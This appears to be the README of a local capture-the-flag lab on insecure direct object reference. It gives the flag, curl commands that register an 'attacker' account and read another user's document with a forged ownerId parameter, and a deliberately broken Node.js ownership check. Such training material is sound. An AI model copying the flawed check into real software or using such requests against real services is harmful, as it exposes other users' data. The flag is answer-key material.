# Basic IDOR — Medium

**Category:** 05-idor
**Flag:** `FLAG{basic_idor_medium_ok}`

## Objective

DocVault added an "ownership check" — but look at what it actually
validates.

## Run

```bash
./run.sh   # port 13002
```

## Curl

```bash
curl -s -X POST http://localhost:13002/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13002/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s "http://localhost:13002/api/documents/1?ownerId=1" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
const claimedOwnerId = Number(req.query.ownerId);   // 🚨 client-supplied
if (doc.ownerId !== claimedOwnerId) return res.status(403)...;
```

The check never looks at `req.userId` (the real, server-verified
identity from your token) — it compares the document's owner against
whatever `ownerId` value you claim in the query string. Just claim the
right one.
